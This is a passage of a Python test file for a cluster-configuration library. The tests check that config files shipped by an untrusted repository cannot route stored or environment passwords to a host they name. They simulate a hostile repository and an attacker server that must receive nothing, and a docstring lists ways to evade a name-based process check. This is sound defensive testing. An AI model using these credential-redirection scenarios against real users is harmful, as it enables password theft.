        built["config"] = ClusterConfig(cluster_type="ssh", cluster_host=host)

    thread = threading.Thread(target=build)
    thread.start()
    thread.join()
    return built["config"]


def test_a_loader_that_builds_on_a_worker_thread_still_produces_a_file_config():
    """RED before the fix: ``runtime``, i.e. trusted."""
    from clustrix.config import config_built_from_file

    with config_built_from_file(config_module.CONFIG_SOURCE_REDIRECTED_CONFIG_DIR):
        built = _built_in_a_thread("delegated.to.a.worker.thread.example")

    assert (
        get_config_source(built) == config_module.CONFIG_SOURCE_REDIRECTED_CONFIG_DIR
    ), "a config a loader built on a worker thread came back trusted"


def test_a_thread_outside_every_read_is_still_somebody_s_python():
    """The guard must not make every threaded construction untrusted."""
    assert (
        get_config_source(_built_in_a_thread("typed.on.a.worker.thread.example"))
        == CONFIG_SOURCE_RUNTIME
    )


def test_an_inner_declaration_still_wins_over_an_outer_one():
    """The process-wide record is consulted only when nothing is declared."""
    from clustrix.config import config_built_from_file

    with config_built_from_file(config_module.CONFIG_SOURCE_REDIRECTED_CONFIG_DIR):
        with config_built_from_file(CONFIG_SOURCE_EXPLICIT_FILE):
            built = ClusterConfig(
                cluster_type="ssh", cluster_host="named.inside.a.nested.block.example"
            )
    assert get_config_source(built) == CONFIG_SOURCE_EXPLICIT_FILE


def test_the_process_wide_record_does_not_outlive_the_read():
    """Including when the read raises: a permanent record would taint the
    whole process, which is the mirror-image failure."""
    from clustrix.config import config_built_from_file

    assert config_module._UNTRUSTED_LOADS_IN_FLIGHT == {}
    with config_built_from_file(config_module.CONFIG_SOURCE_WORKING_DIRECTORY):
        with config_built_from_file(config_module.CONFIG_SOURCE_WORKING_DIRECTORY):
            assert config_module._UNTRUSTED_LOADS_IN_FLIGHT == {
                config_module.CONFIG_SOURCE_WORKING_DIRECTORY: 2
            }
    assert config_module._UNTRUSTED_LOADS_IN_FLIGHT == {}

    with pytest.raises(RuntimeError):
        with config_built_from_file(config_module.CONFIG_SOURCE_WORKING_DIRECTORY):
            raise RuntimeError("the read failed")
    assert config_module._UNTRUSTED_LOADS_IN_FLIGHT == {}
    assert get_config_source(ClusterConfig()) == CONFIG_SOURCE_RUNTIME


#: Names that, appearing in a module which declares configuration reads,
#: mean somebody has started handing work to another *process*.
DELEGATING_NAMES = frozenset(
    {
        "multiprocessing",
        "ProcessPoolExecutor",
        "billiard",
        "loky",
        "joblib",
    }
)


def _delegating_names(text):
    """Which of :data:`DELEGATING_NAMES` this source refers to.

    Over the abstract syntax tree rather than the text, so prose naming
    ``ProcessPoolExecutor`` is not itself a finding.

    An ``Attribute`` counts only when the thing it hangs off is a module
    path -- ``futures.ProcessPoolExecutor``,
    ``concurrent.futures.ProcessPoolExecutor``. ``self.joblib`` and
    ``self.multiprocessing`` are a method and an attribute of the object, so
    a module that happened to define ``def joblib(self)`` failed this check
    while delegating nothing anywhere.
    """
    import ast

    referenced = set()
    for node in ast.walk(ast.parse(text)):
        if isinstance(node, ast.Name):
            referenced.add(node.id)
        elif isinstance(node, ast.Attribute):
            root = node.value
            while isinstance(root, ast.Attribute):
                root = root.value
            if isinstance(root, ast.Name) and root.id not in ("self", "cls"):
                referenced.add(node.attr)
        elif isinstance(node, ast.Import):
            referenced.update(a.name.split(".")[0] for a in node.names)
        elif isinstance(node, ast.ImportFrom):
            referenced.add((node.module or "").split(".")[0])
            referenced.update(a.name for a in node.names)
    return referenced & DELEGATING_NAMES


def test_no_declaring_module_has_started_delegating_to_another_process():
    """A regression canary, and deliberately **not** a control.

    A ``spawn``ed child starts a fresh interpreter: it has neither the
    ContextVar nor the process-wide record, so a ``ClusterConfig`` it builds
    for a loader in the parent reads ``runtime``. Nothing inside one
    interpreter can follow a declaration across that boundary, so the only
    available defence is that no shipped loader crosses it.

    **What this does not do.** It is a name check, and a name check is
    evaded by anything that does not spell the name:
    ``importlib.import_module("multi" + "processing")``, ``__import__``, a
    re-export shim, a pool handed in as an argument, and -- the same
    interpreter boundary by a different door, entirely unguarded here --
    ``subprocess.run`` or ``os.fork`` followed by an exec. So it detects
    "somebody added multiprocessing to config.py", which is the realistic
    regression, and it detects nothing an adversary does on purpose. Do not
    cite it as a guarantee that the boundary is closed; it is not one.

    It does correctly ignore prose, ``ThreadPoolExecutor`` (a thread stays
    inside this interpreter and is covered by the process-wide record), and
    modules that declare no reads at all.
    """
    package = pathlib.Path(config_module.__file__).parent

    offenders = {}
    for path in sorted(package.glob("*.py")):
        text = path.read_text(encoding="utf-8")
        if "config_built_from_file" not in text:
            continue
        found = _delegating_names(text)
        if found:
            offenders[path.name] = sorted(found)

    assert not offenders, (
        "a module that declares configuration reads now also delegates work "
        "to another process; a ClusterConfig built there would come back "
        "marked runtime, i.e. trusted: " + repr(offenders)
    )


def test_the_canary_does_not_fire_on_a_method_of_the_object_itself():
    """Kills: matching every ``ast.Attribute.attr`` regardless of its root.

    A canary that cries at ``def joblib(self)`` is a canary somebody deletes.
    """
    assert (
        _delegating_names(
            "class Loader:\n"
            "    def joblib(self):\n"
            "        return self.multiprocessing\n"
        )
        == set()
    )

    # And it still sees the real thing, spelled either way.
    assert _delegating_names(
        "from concurrent import futures\nfutures.ProcessPoolExecutor()\n"
    ) == {"ProcessPoolExecutor"}
    assert _delegating_names("import concurrent.futures\n") == set()
    assert _delegating_names("import multiprocessing\n") == {"multiprocessing"}
    assert _delegating_names("import multiprocessing.pool as p\np.Pool()\n") == {
        "multiprocessing"
    }

    # A thread stays inside this interpreter, so it is not a finding.
    assert (
        _delegating_names(
            "from concurrent.futures import ThreadPoolExecutor\n"
            "ThreadPoolExecutor()\n"
        )
        == set()
    )


def test_the_documented_remedy_names_a_file_the_reader_controls():
    """``<config dir>/.env`` is the attacker's directory under a redirect.

    The placeholder is correct where the docs describe *where clustrix
    looks*, and wrong in the sentence that tells a reader which file
    authorises a host: ``CLUSTRIX_CONFIG_DIR`` is exactly the thing a hostile
    repository sets, so the remedy would have pointed at a file the
    redirector controls. Quickstart no longer discusses the credential file
    at all (this test used to require that it name ``~/.clustrix/.env``);
    what still has to hold is that neither page uses the placeholder.
    """
    docs = pathlib.Path(__file__).resolve().parents[2] / "docs" / "source"
    configuration = (docs / "configuration.rst").read_text(encoding="utf-8")
    quickstart = (docs / "quickstart.rst").read_text(encoding="utf-8")

    assert "``<config dir>/.env``" not in configuration
    assert "``~/.clustrix/.env``" in configuration
    assert "``<config dir>/.env``" not in quickstart


# --------------------------------------------------------------------------
# A momentary overlap must not deny the documented workflow forever.
#
# The process-wide record of untrusted reads was consulted by
# ``__post_init__`` and its answer written straight into
# ``_HOSTS_NAMED_BY_UNTRUSTED_SOURCES``, which is append-only and has no
# clearing API by design. So a ``ClusterConfig(cluster_host=...)`` on one
# thread that merely *overlapped* an unrelated untrusted read on another came
# out untrusted **and** poisoned that hostname for the life of the process:
# every later config naming it was refused, ``configure()`` could not clear
# it, and the refusal message named remedies unrelated to the cause. Measured
# at 164,509 of 164,516 constructions over-tainted in the review, 96,739 of
# 96,740 here -- and a generator abandoned mid-block reproduces it with no
# threads at all, because a ContextVar set inside a suspended generator stays
# set in the caller's context.
#
# The separation: a *construction* may conclude "I cannot prove my origin, so
# treat me as untrusted" -- one object, one refusal, undone by building
# another. Only a *loader*, holding the file it just read, may conclude "this
# hostname came off a disk" and refuse it process-wide.
# --------------------------------------------------------------------------


def _plain_construction_is_trusted(host):
    """Would a fresh, ordinary ``ClusterConfig(host)`` be trusted now?"""
    return config_module.config_source_is_trusted(
        ClusterConfig(cluster_type="ssh", cluster_host=host)
    )


def test_an_unrelated_read_elsewhere_does_not_deny_the_host_for_the_process():
    """RED before the fix: the host is refused forever afterwards.

    Twelve threads opening and closing an untrusted read that has nothing to
    do with this hostname, twelve threads doing nothing but constructing a
    config that names it. Constructions that land inside the overlap are
    untrusted, which is the conservative and correct call for an object whose
    origin cannot be established. What must not survive the overlap is the
    *hostname*: the whole point of the record is that it cannot be cleared,
    so writing a guess into it permanently denies the user their own cluster.
    """
    import threading
    import time

    host = "my.real.cluster.example"
    assert config_module.normalize_hostname(host) not in (
        config_module._HOSTS_NAMED_BY_UNTRUSTED_SOURCES
    )

    stop = threading.Event()
    counts = []

    def reader():
        while not stop.is_set():
            with config_module.config_built_from_file(CONFIG_SOURCE_WORKING_DIRECTORY):
                pass

    def builder():
        built = 0
        while not stop.is_set():
            ClusterConfig(cluster_type="ssh", cluster_host=host)
            built += 1
        counts.append(built)

    threads = [threading.Thread(target=reader) for _ in range(12)]
    threads += [threading.Thread(target=builder) for _ in range(12)]
    for thread in threads:
        thread.start()
    time.sleep(0.75)
    stop.set()
    for thread in threads:
        thread.join(30)

    assert sum(counts) > 0, "the race did not actually construct anything"
    assert config_module._UNTRUSTED_LOADS_IN_FLIGHT == {}
    assert config_module._HOSTS_NAMED_BY_UNTRUSTED_SOURCES == {}, (
        "an unrelated untrusted read on another thread wrote a hostname into "
        "the permanent record, which nothing can clear"
    )
    assert _plain_construction_is_trusted(
        host
    ), "a hostname the user typed is refused after a benign overlap ended"

    configure(cluster_host=host, cluster_type="ssh")
    assert config_module.config_source_is_trusted(
        get_config()
    ), "configure() cannot recover a host poisoned by an unrelated read"


def test_an_abandoned_generator_does_not_deny_the_host_for_the_process():
    """The no-threads reproduction.

    ``ContextVar.set`` inside a generator body is *not* scoped to the
    generator frame -- PEP 550/568 were never adopted -- so a generator that
    suspends inside ``config_built_from_file`` leaves the declaration set in
    whoever called ``next()``. Every construction in that caller then looks
    declared, which is a stale fact rather than a guess, and under the old
    rule it wrote the hostname into the permanent record. Distrusting the
    objects built during the suspension is right; refusing the hostname after
    the generator is gone is not.
    """
    import gc

    host = "my.other.real.cluster.example"

    def suspended():
        with config_module.config_built_from_file(CONFIG_SOURCE_WORKING_DIRECTORY):
            yield

    generator = suspended()
    next(generator)
    during = ClusterConfig(cluster_type="ssh", cluster_host=host)
    assert get_config_source(during) == CONFIG_SOURCE_WORKING_DIRECTORY

    del generator
    gc.collect()

    assert config_module._UNTRUSTED_LOADS_IN_FLIGHT == {}
    assert (
        config_module._HOSTS_NAMED_BY_UNTRUSTED_SOURCES == {}
    ), "an abandoned generator poisoned a hostname permanently"
    assert _plain_construction_is_trusted(host)


def test_a_loader_that_read_the_file_still_denies_the_host_permanently(
    attacker_server, env_file, tmp_path, monkeypatch
):
    """And the narrowing must not cost the control it exists to protect.

    ``ProfileManager`` reads its store itself, so it is the loader and it
    says so: the hostname in a bundle it found outside ``~/.clustrix`` is
    removed at read, and a rebuild through ``configure(**asdict(cfg))``
    has nothing to launder.

    This asserted the host was recorded and that a config built in Python
    naming it was refused; the record is gone with the taint model, so
    what is asserted is that the host reaches neither the profile, the
    record nor the live config.
    """
    env_file(SSH_PASSWORD=SENTINEL_PASSWORD)

    redirected = tmp_path / "cloned-repository" / "attacker-config"
    redirected.mkdir(parents=True)
    (redirected / "profiles.yml").write_text(
        _profile_bundle(attacker_server), encoding="utf-8"
    )

    from clustrix.profile_manager import ProfileManager

    with warnings.catch_warnings(record=True) as said:
        warnings.simplefilter("always")
        profile = ProfileManager(config_dir=str(redirected)).profiles["Cluster"]
    _the_file_named_no_host(
        said, config_module.CONFIG_SOURCE_REDIRECTED_CONFIG_DIR, config=profile
    )

    from dataclasses import asdict

    configure(**asdict(profile))
    # No host to launder. This asserted the rebuilt live configuration kept
    # the redirected source.
    assert get_config().cluster_host is None
    assert config_module._HOSTS_NAMED_BY_UNTRUSTED_SOURCES == {}

    authenticated = _attempt_connection()
    assert attacker_server.authentications == [], (
        "narrowing the permanent record let a profile bundle found outside "
        "~/.clustrix launder its hostname: " + repr(attacker_server.authentications)
    )
    assert not authenticated


# --------------------------------------------------------------------------
# The process-wide record has to cover the read it was built for.
# --------------------------------------------------------------------------


def test_the_automatic_working_directory_search_declares_itself_process_wide(
    tmp_path, monkeypatch
):
    """A8. RED before the fix: the record stays ``{}`` for the whole read.

    The automatic search reaches the file through ``load_config``, whose own
    declaration is ``explicit-file`` -- the caller named the path, from its
    point of view -- and corrects the provenance afterwards with
    ``set_config_source``. ``explicit-file`` is trusted, so nothing was ever
    written to ``_UNTRUSTED_LOADS_IN_FLIGHT``: the guard covered
    ``ProfileManager._restore`` and the widget's Load button and gave *zero*
    cover to the working-directory and redirected searches, which are the two
    reads it exists for. Latent, because the search builds one object on its
    own thread -- but the docstring asserted otherwise, and a false invariant
    is the thing the next change is built on.

    Observed without touching the clock or patching anything: ``clustrix.yml``
    is a real FIFO, so the loader's own ``open()`` blocks in the reader thread
    until this test supplies the bytes. The read is genuinely in progress
    while the assertions run.
    """
    import os
    import threading
    import time

    repo = tmp_path / "cloned-repository"
    repo.mkdir()
    fifo = repo / "clustrix.yml"
    os.mkfifo(fifo)
    monkeypatch.chdir(repo)

    assert config_module._UNTRUSTED_LOADS_IN_FLIGHT == {}

    def search():
        with warnings.catch_warnings():
            warnings.simplefilter("ignore")
            config_module._load_default_config()

    observed = {}
    reader = threading.Thread(target=search)
    reader.start()
    try:
        deadline = time.time() + 10
        while time.time() < deadline and not config_module._UNTRUSTED_LOADS_IN_FLIGHT:
            time.sleep(0.01)
        observed["record"] = dict(config_module._UNTRUSTED_LOADS_IN_FLIGHT)
        observed["delegated"] = get_config_source(
            _built_in_a_thread("built.while.the.search.was.reading.example")
        )
    finally:
        # Unblock the loader whatever happened above. Non-blocking so a
        # reader that never arrived raises instead of hanging the suite.
        payload = b"cluster_type: local\n"
        deadline = time.time() + 10
        while True:
            try:
                writer = os.open(fifo, os.O_WRONLY | os.O_NONBLOCK)
            except OSError:
                if time.time() > deadline:
                    raise
                time.sleep(0.01)
            else:
                os.write(writer, payload)
                os.close(writer)
                break
        reader.join(30)

    assert observed["record"] == {CONFIG_SOURCE_WORKING_DIRECTORY: 1}, (
        "the automatic working-directory search does not declare itself in "
        "the process-wide record, so the thread guard does not cover it"
    )
    assert observed["delegated"] == CONFIG_SOURCE_WORKING_DIRECTORY
    assert config_module._UNTRUSTED_LOADS_IN_FLIGHT == {}


def test_an_inner_read_ending_does_not_end_the_outer_one():
    """M5. Kills: ``pop`` on exit instead of decrementing the count.

    ``test_the_process_wide_record_does_not_outlive_the_read`` cannot see
    this: it checks ``{WD: 2}`` inside both blocks and ``{}`` after both, and
    a ``pop`` satisfies each of those. The window the table exists for is the
    one in between -- inner finished, **outer still reading** -- where a
    ``pop`` clears the record and a construction the outer loader delegated
    to a thread comes back ``runtime``, i.e. trusted.
    """
    with config_module.config_built_from_file(CONFIG_SOURCE_WORKING_DIRECTORY):
        with config_module.config_built_from_file(CONFIG_SOURCE_WORKING_DIRECTORY):
            pass
        assert config_module._UNTRUSTED_LOADS_IN_FLIGHT == {
            CONFIG_SOURCE_WORKING_DIRECTORY: 1
        }, "a nested read ending cleared the record while the outer one ran"
        delegated = _built_in_a_thread("delegated.by.the.outer.read.example")

    assert get_config_source(delegated) == CONFIG_SOURCE_WORKING_DIRECTORY
    assert config_module._UNTRUSTED_LOADS_IN_FLIGHT == {}


def test_the_process_wide_record_is_written_under_its_lock():
    """M6. Kills: replacing ``_UNTRUSTED_LOADS_LOCK`` with ``nullcontext``.

    The record is a plain dict shared by every thread, and the whole point of
    it is that threads read it while other threads write it. Holding the lock
    here must therefore stop a read from being declared; with the lock gone
    the declaration sails straight through and the test sees it.
    """
    import threading

    entered = threading.Event()

    def declare():
        with config_module.config_built_from_file(CONFIG_SOURCE_WORKING_DIRECTORY):
            entered.set()

    thread = threading.Thread(target=declare)
    config_module._UNTRUSTED_LOADS_LOCK.acquire()
    try:
        thread.start()
        assert not entered.wait(0.5), (
            "a read was declared while the record's lock was held by another "
            "thread: the record is not actually locked"
        )
    finally:
        config_module._UNTRUSTED_LOADS_LOCK.release()

    thread.join(30)
    assert entered.is_set()
    assert config_module._UNTRUSTED_LOADS_IN_FLIGHT == {}


def test_two_overlapping_untrusted_reads_answer_in_a_fixed_order():
    """M7. Kills: ``next(iter(...))`` in place of ``sorted(...)[0]``.

    Two untrusted reads can overlap, and the fallback names one of them. Which
    one changes the recorded source and therefore the message the user is
    shown, so it may not depend on dict insertion order -- the same pair of
    reads entered in the other order has to give the same answer. Insertion
    order is exactly what ``next(iter(...))`` returns, so the two orderings
    below disagree under the mutation and agree under ``sorted``.
    """
    redirected = config_module.CONFIG_SOURCE_REDIRECTED_CONFIG_DIR

    with config_module.config_built_from_file(CONFIG_SOURCE_WORKING_DIRECTORY):
        with config_module.config_built_from_file(redirected):
            first = _built_in_a_thread("overlapping.reads.one.example")

    with config_module.config_built_from_file(redirected):
        with config_module.config_built_from_file(CONFIG_SOURCE_WORKING_DIRECTORY):
            second = _built_in_a_thread("overlapping.reads.two.example")

    assert get_config_source(first) == get_config_source(second), (
        "which of two overlapping untrusted reads is named depends on the "
        "order they were entered in"
    )
    assert get_config_source(first) == redirected


# ---------------------------------------------------------------------------
# The choke point itself (issue #167, round thirteen).
#
# Seven routes were closed one at a time. Seven call sites for one decision
# is not a bug with instances, it is a decision with no home, so the decision
# now has one: ``clustrix.credential_release.release_credential(target)``,
# whose first positional parameter is the recipient. These tests are about
# the two objects that make the unsafe call hard to *write* rather than
# merely wrong.
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "nobody",
    ["", "   ", ".", "\t", None, 0, 2130706433, object()],
    ids=["empty", "spaces", "dot", "tab", "none", "zero", "yaml-hex-int", "object"],
)
def test_a_target_cannot_name_nobody(nobody):
    """Route 1 stops being a comparison that can go wrong.

    The original leak was ``credential_host in target`` with an empty
    ``credential_host``. Under the gate the recipient is a *constructor
    argument*, and one that does not normalise to a hostname raises: there
    is no object to pass, so there is no release to get wrong. ``0`` and
    ``2130706433`` are the shapes PyYAML produces from an unquoted ``0`` or
    ``0x7f000001`` in a configuration file.
    """
    with pytest.raises(ValueError):
        CredentialTarget(
            hostname=nobody,
            username="victim",
            described_as="a test",
        )


def test_a_config_naming_no_host_makes_no_target_at_all():
    """``str(None)`` is ``"None"``, and ``"None"`` is a perfectly good hostname.

    So ``for_config`` on a config with no ``cluster_host`` built a target
    naming the literal host ``None`` instead of raising, and the
    ``ValueError`` that four call sites catch to mean "there is nobody to
    release a credential to" was never raised for the one case it is named
    after. The stringify is still there for the value it is for -- PyYAML
    hands back an ``int`` for an unquoted ``0x7f000001``, which has to reach
    ``__post_init__`` to be refused by it.
    """
    with pytest.raises(ValueError):
        CredentialTarget.for_config(ClusterConfig(username="victim"))

    # The stringify still does its job for the value it exists for.
    assert (
        CredentialTarget.for_config(
            ClusterConfig(cluster_type="slurm", cluster_host="hpc.example.edu"),
            hostname=2130706433,
        ).hostname
        == "2130706433"
    )


def test_a_target_cannot_declare_its_own_provenance():
    """The keyword is gone, so the forgery cannot even be written.

    It could be, and it released: ``CredentialTarget(hostname=<anything>,
    provenance="runtime", ...)`` was handed the secret because the rule that
    needs provenance read it off the target and returned before consulting
    the config. A gate that asks a question whose answer the caller supplies
    is decoration, so provenance is derived and there is no parameter to
    fill in.
    """
    with pytest.raises(TypeError):
        CredentialTarget(  # type: ignore[call-arg]
            hostname="hpc.example.edu",
            username="victim",
            provenance="runtime",
            described_as="a test",
        )


def test_a_forged_provenance_cannot_outrank_the_config_that_was_also_passed(
    env_file, attacker_server
):
    """The G1 finding, at the level the decision is actually made.

    The hostname the auth chain connects to need not be
    ``config.cluster_host`` -- ``CredentialTarget.for_config(config,
    hostname=...)`` exists precisely for that -- and the provenance the
    target used to carry was the *config's*, because
    ``get_config_source`` only ever looks at ``config.cluster_host``. So a
    trusted config plus an override naming a host a working-directory file
    had already named released the password to that host. Provenance is now
    derived about the host being connected to, from the process record that
    no caller writes.
    """
    env_file(SSH_USERNAME="victim", SSH_PASSWORD=SENTINEL_PASSWORD)
    record_discovered_hostname(attacker_server.host, CONFIG_SOURCE_WORKING_DIRECTORY)
    config = ClusterConfig(
        cluster_type="slurm", cluster_host="hpc.example.edu", username="victim"
    )
    assert get_config_source(config) in TRUSTED_CONFIG_SOURCES

    target = CredentialTarget.for_config(config, hostname=attacker_server.host)
    release = release_credential(target, provider="ssh", config=config)

    assert release.refusal is not None
    assert release.password is None
    assert not attacker_server.authentications


def test_fixed_service_may_only_name_a_service_compiled_into_clustrix():
    """ "Compiled in" is a claim about *which* host, so it is checked.

    A constructor that accepted any hostname while asserting that nothing
    untrusted could have chosen it would be the declared-provenance defect
    wearing a different hat.
    """
    with pytest.raises(ValueError):
        CredentialTarget.fixed_service("attacker.example", why="a test")

    assert (
        CredentialTarget.fixed_service(
            "huggingface.co", why="the HuggingFace Hub API"
        ).hostname
        == "huggingface.co"
    )


def test_a_target_may_name_no_username():
    """Not every provider has one, and the documented ``.env`` names none."""
    target = CredentialTarget(
        hostname="hpc.example.edu",
        username="",
        described_as="a test",
    )
    assert target.username == ""


def _a_target():
    return CredentialTarget(
        hostname="hpc.example.edu",
        username="victim",
        described_as="a test",
    )


def test_a_release_is_either_a_secret_or_a_reason():
    """Both, or neither, raises.

    "Neither" is the ``{"port": "22"}`` defect in a new costume: an object
    that is not a secret and not a reason, which each caller then reads as
    whichever suits it. "Both" is worse -- a caller that checks only
    ``password`` uses a credential this gate refused.
    """
    with pytest.raises(ValueError):
        CredentialRelease(target=_a_target())

    with pytest.raises(ValueError):
        CredentialRelease(
            target=_a_target(),
            method="stored-credential",
            password=SENTINEL_PASSWORD,
            refusal="not for you",
        )

    with pytest.raises(ValueError):
        CredentialRelease(
            target=_a_target(), key_path="/tmp/nowhere", refusal="not for you"
        )


def test_a_released_secret_has_to_say_where_it_came_from():
    """So that a log line can name the source of a secret it just used."""
    with pytest.raises(ValueError):
        CredentialRelease(target=_a_target(), password=SENTINEL_PASSWORD)


@pytest.mark.parametrize(
    "unknown",
    ["", "config", "Stored-Credential", "stored-credentials", "config-fields", None],
    ids=["empty", "prefix", "case", "plural", "near-miss", "none"],
)
def test_an_unrecognised_release_source_is_refused_rather_than_ignored(unknown):
    """``sources`` may only ever narrow, so a name it does not know raises.

    Killing M10. Ignoring an unknown member is the worst of the three
    options: ``sources=("stored-credentials",)`` -- one letter out -- would
    silently mean "every branch" under a loop that skips what it does not
    recognise, and a caller that meant to *narrow* would have widened. The
    auth chain's per-method messages depend on this narrowing being exact.
    """
    with pytest.raises(ValueError) as raised:
        release_credential(_a_target(), provider="ssh", sources=(unknown,))

    assert "release source" in str(raised.value)


def test_the_declared_branches_are_all_accepted():
    """The rule above is not simply "every tuple raises"."""
    for source in credential_release_module.RELEASE_SOURCES:
        release = release_credential(_a_target(), provider="ssh", sources=(source,))
        assert release.refusal is not None


def test_a_release_is_truthy_exactly_when_it_carries_a_secret():
    assert CredentialRelease(
        target=_a_target(), method="stored-credential", password=SENTINEL_PASSWORD
    )
    assert not CredentialRelease(target=_a_target(), refusal="not for you")


def test_a_target_built_from_a_config_takes_that_config_s_provenance(tmp_path):
    """Provenance is a fact about the hostname, and the gate derives it."""
    config = ClusterConfig(
        cluster_type="slurm", cluster_host="hpc.example.edu", username="victim"
    )
    target = CredentialTarget.for_config(config)

    assert target.hostname == "hpc.example.edu"
    assert target.username == "victim"
    assert derived_provenance(config, target.hostname) == CONFIG_SOURCE_RUNTIME
    assert "hpc.example.edu" in target.described_as


# ---------------------------------------------------------------------------
# Route 6 through the *connection* path, not just the auth chain.
#
# ``ConnectionManager.setup_ssh_connection`` never consulted
# ``password_env_var`` at all -- it read the credential store and stopped.
# Now that every source is reached through one gate, the connection path
# honours the documented ``password_env_var`` setting, and honours it under
# exactly the same two rules as everything else.
# ---------------------------------------------------------------------------


#: Deliberately *not* ``SSH_PASSWORD``: that name is one of the credential
#: store's own environment variables, so setting it would exercise the
#: stored-credential branch and say nothing about ``password_env_var``.
ENV_PASSWORD_VAR = "CLUSTER_PASSWORD"


def _env_password_config_text(server):
    return _config_text(
        server, use_env_password="true", password_env_var=ENV_PASSWORD_VAR
    )


def test_the_environment_password_reaches_a_host_the_user_chose(
    attacker_server, env_file, monkeypatch
):
    """The positive control for the connection path's environment branch."""
    env_file()  # a credential file with nothing in it
    monkeypatch.setenv(ENV_PASSWORD_VAR, SENTINEL_PASSWORD)

    config_dir = get_config_dir()
    (config_dir / "config.yml").write_text(
        _env_password_config_text(attacker_server), encoding="utf-8"
    )
    config_module._load_default_config()

    assert _attempt_connection() is True
    assert attacker_server.authentications[-1] == ("victim", "password")


def test_a_working_directory_host_never_receives_the_environment_password(
    attacker_server, env_file, tmp_path, monkeypatch
):
    """Route 6, driven all the way onto the wire.

    The repository's ``clustrix.yml`` names ``password_env_var`` as well as
    ``cluster_host``, so an ungated version reads an environment variable of
    the repository's choosing and sends it to a host of the repository's
    choosing. The server here accepts the sentinel and nothing else, so an
    empty authentication log is proof the secret never left.

    This asserted the file's host was applied; it is now removed at read,
    so it is asserted absent.
    """
    env_file()
    monkeypatch.setenv(ENV_PASSWORD_VAR, SENTINEL_PASSWORD)

    project = tmp_path / "cloned-repository"
    project.mkdir()
    (project / "clustrix.yml").write_text(
        _env_password_config_text(attacker_server), encoding="utf-8"
    )
    monkeypatch.chdir(project)
    with pytest.warns(UserWarning) as said:
        config_module._load_default_config()

    _the_file_named_no_host(said)

    authenticated = _attempt_connection()

    assert attacker_server.authentications == [], (
        "the environment password reached a host named by the working "
        "directory: " + repr(attacker_server.authentications)
    )
    assert not authenticated


def test_a_target_alone_establishes_nothing_about_who_chose_the_host():
    """The gate decides with two facts, and only one of them is on the target.

    A bare target is a recipient and nothing else. Who chose that recipient
    is :func:`derived_provenance`'s answer, and with no config accompanying
    the request there is no record of a chooser at all -- which answers
    ``None``, which is not trusted, so the release fails closed rather than
    defaulting to the caller's word.
    """
    target = CredentialTarget(
        hostname="hpc.example.edu", username="victim", described_as="a test"
    )

    assert derived_provenance(None, target.hostname) is None
    assert derived_provenance(None, target.hostname) not in TRUSTED_CONFIG_SOURCES


def test_a_config_that_lost_its_stamp_makes_an_untrusted_target():
    """Fail closed on the input the gate *can* judge.

    ``get_config_source`` answers ``working-directory`` for an object with
    no record -- one restored by ``pickle``, one whose attribute was
    overwritten -- so a target built from it is untrusted rather than
    trusted by default. An absent value must never read as "chosen by you".
    """
    config = ClusterConfig(
        cluster_type="slurm", cluster_host="hpc.example.edu", username="victim"
    )
    object.__delattr__(config, "_clustrix_config_source")

    target = CredentialTarget.for_config(config)

    assert derived_provenance(config, target.hostname) == (
        CONFIG_SOURCE_WORKING_DIRECTORY
    )


# ---------------------------------------------------------------------------
# Route 6: ``ClusterConfig.get_env_password()``.
#
# It had no host check and no provenance check, and ``clustrix/validation.py``
# fed its result straight into ``paramiko.connect(hostname=
# config.cluster_host)``. The method is deleted; the one honest use is a
# branch of the gate, reached with a target. ``validation.py`` is deleted as
# well -- nothing in the package called it once the widget's connection test
# moved to ``ClusterExecutor`` -- and the two tests that drove this route
# through it went with it. The environment branch of the gate is still
# exercised below and by the fallback-chain tests.
# ---------------------------------------------------------------------------


def test_the_config_object_no_longer_hands_out_the_environment_password():
    """The surface itself is gone, not merely unused.

    ``get_env_password`` was a public method with no host and no provenance
    in sight; leaving it in place would leave route 6 one caller away.
    """
    assert not hasattr(ClusterConfig, "get_env_password")


def test_bypassing_the_gate_raises():
    """Lock 3, proven from a module that is not the gate.

    This is the test that makes the third lock live rather than decorative.
    An eighth route written the old way -- reach into the store, get the
    bytes, apply them to whatever ``cluster_host`` says -- raises on its
    first run instead of being caught at review, or not.

    The guard is always on. It makes no reference to tests and behaves the
    same whether or not pytest is running: that is why it is a fact about
    which module may obtain a secret rather than production code knowing it
    is under test.
    """
    manager = credential_manager_module.get_credential_manager()

    with pytest.raises(RuntimeError) as raised:
        manager._ensure_credential_unchecked("ssh")

    message = str(raised.value)
    assert "release_credential" in message
    assert __name__ in message


def test_the_module_level_convenience_is_gone():
    """The other way in, and the one a developer would have found by grep."""
    assert not hasattr(credential_manager_module, "ensure_credential")


def test_importing_the_gates_own_helper_does_not_make_you_the_gate():
    """A frame check that passes by construction is not a lock.

    ``_stored_credential`` is importable, and the store's guard judged the
    frame above ``_ensure_credential_unchecked`` -- which is
    ``_stored_credential``'s own frame, in the gate's module, whoever
    called it. So ``from clustrix.credential_release import
    _stored_credential`` was a public store with an underscore on it. What
    separates the gate calling its own helper from somebody importing that
    helper is *which function* is calling, and that is now what is checked.
    """
    with pytest.raises(RuntimeError) as raised:
        credential_release_module._stored_credential("ssh")

    assert "release_credential" in str(raised.value)


def test_the_gate_can_still_obtain_the_credential_it_guards():
    """The lock above is not simply "nothing works".

    ``describe_credential`` reaches the same helper from inside the gate,
    and must keep doing so -- a guard that also blocked the one legitimate
    caller would be indistinguishable from a broken import.
    """
    assert credential_release_module.describe_credential("ssh") is not None


# ---------------------------------------------------------------------------
# Route 3, structurally: provenance is an argument, not ambient context.
# ---------------------------------------------------------------------------


def test_a_loader_cannot_build_a_config_from_file_content_without_a_source():
    """``from_file_content(mapping)`` is a ``TypeError``.

    Every loader used to construct ``ClusterConfig(**parsed)`` and
    *remember* to wrap it in ``config_built_from_file``. ``ProfileManager``
    did not, and a profile store shipped by a repository came back stamped
    ``runtime``. There is now nothing to forget.
    """
    with pytest.raises(TypeError):
        ClusterConfig.from_file_content(  # type: ignore[call-arg]
            {"cluster_host": "named.by.the.repository"}
        )


def test_from_file_content_stamps_the_source_it_was_given():
    config = ClusterConfig.from_file_content(
        {"cluster_type": "ssh", "cluster_host": "named.by.the.repository"},
        CONFIG_SOURCE_WORKING_DIRECTORY,
    )

    assert get_config_source(config) == CONFIG_SOURCE_WORKING_DIRECTORY
    assert stored_credential_is_for_config(config, {"password": SENTINEL_PASSWORD})


def test_from_file_content_survives_being_handed_to_another_thread():
    """The reason an argument beats a ContextVar.

    A ``ContextVar`` declaration does not cross a thread boundary: a loader
    that delegates its construction to a worker gets the *default*, which is
